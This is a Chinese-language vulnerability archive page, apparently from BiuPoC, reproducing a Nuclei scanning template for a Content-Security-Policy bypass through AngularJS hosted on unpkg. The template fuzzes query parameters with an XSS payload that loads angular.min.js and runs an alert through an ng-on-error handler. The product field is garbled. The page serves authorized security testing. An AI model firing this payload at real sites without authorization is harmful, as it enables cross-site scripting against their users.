---
title: 'unpkg-angular-csp-bypass: Content-Security-Policy Bypass - Unpkg Angular'
cve: ''
severity: 中危
type: ''
vendor: ''
product: unpkanggalercspp bypass
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/unpkg-angular-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/QYk5dxlWxjsfIeoqUbQai-UvX86j40c3gLXFrlacSouT9DvtwXwVJmUpBrnxcnR1P5_NrLEKwF4_gLxzE9zdpRpjv5K4kzP8hTC3rMyu4QZUhycEF5cd
references:
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://github.com/CanardMandarin/csp-bypass
- https://s4e.io/tools/unpkg-angular-content-security-policy-bypass-scanner
- https://unpkg.com/csp-bypass@1.0.2/dist/sval-classic.js
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://book.jorianwoltjer.com/web/client-side/cross-site-scripting-xss/content-security-policy-csp
- https://stackoverflow.com/questions/71513983/add-unpkg-to-content-security-policy-csp
---

# unpkg-angular-csp-bypass: Content-Security-Policy Bypass - Unpkg Angular

> 数据来源：[BiuPoC](https://poc.biu.life/ti/QYk5dxlWxjsfIeoqUbQai-UvX86j40c3gLXFrlacSouT9DvtwXwVJmUpBrnxcnR1P5_NrLEKwF4_gLxzE9zdpRpjv5K4kzP8hTC3rMyu4QZUhycEF5cd) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：unpkanggalercspp bypass
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: unpkg-angular-csp-bypass

info:
  name: Content-Security-Policy Bypass - Unpkg Angular
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,unpkg-angular,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "unpkg.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: unpkg_angular_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://unpkg.com/angular@1.8.3/angular.min.js"></script><div ng-app><img src=x ng-on-error="window=$event.target.ownerDocument.defaultView;window.alert(window.origin);">'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "unpkg_angular_csp_xss == true"
# digest: 4a0a0047304502203bdb3eb9aaa82ea30a2eadea158f456d3fa434f65bae7937dec9e48927e2cd6a022100df0c87331a66c8cd4bc5ee8444f4db356504c52002d97959cc480ff824dabda3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_unpkg-angular-csp-bypass-content-security-policy-bypass-unpkg-angular.yaml`](../../pocs/2025/2025_unpkg-angular-csp-bypass-content-security-policy-bypass-unpkg-angular.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/unpkg-angular-csp-bypass.yaml
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://github.com/CanardMandarin/csp-bypass
- https://s4e.io/tools/unpkg-angular-content-security-policy-bypass-scanner
- https://unpkg.com/csp-bypass@1.0.2/dist/sval-classic.js
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://book.jorianwoltjer.com/web/client-side/cross-site-scripting-xss/content-security-policy-csp
- https://stackoverflow.com/questions/71513983/add-unpkg-to-content-security-policy-csp
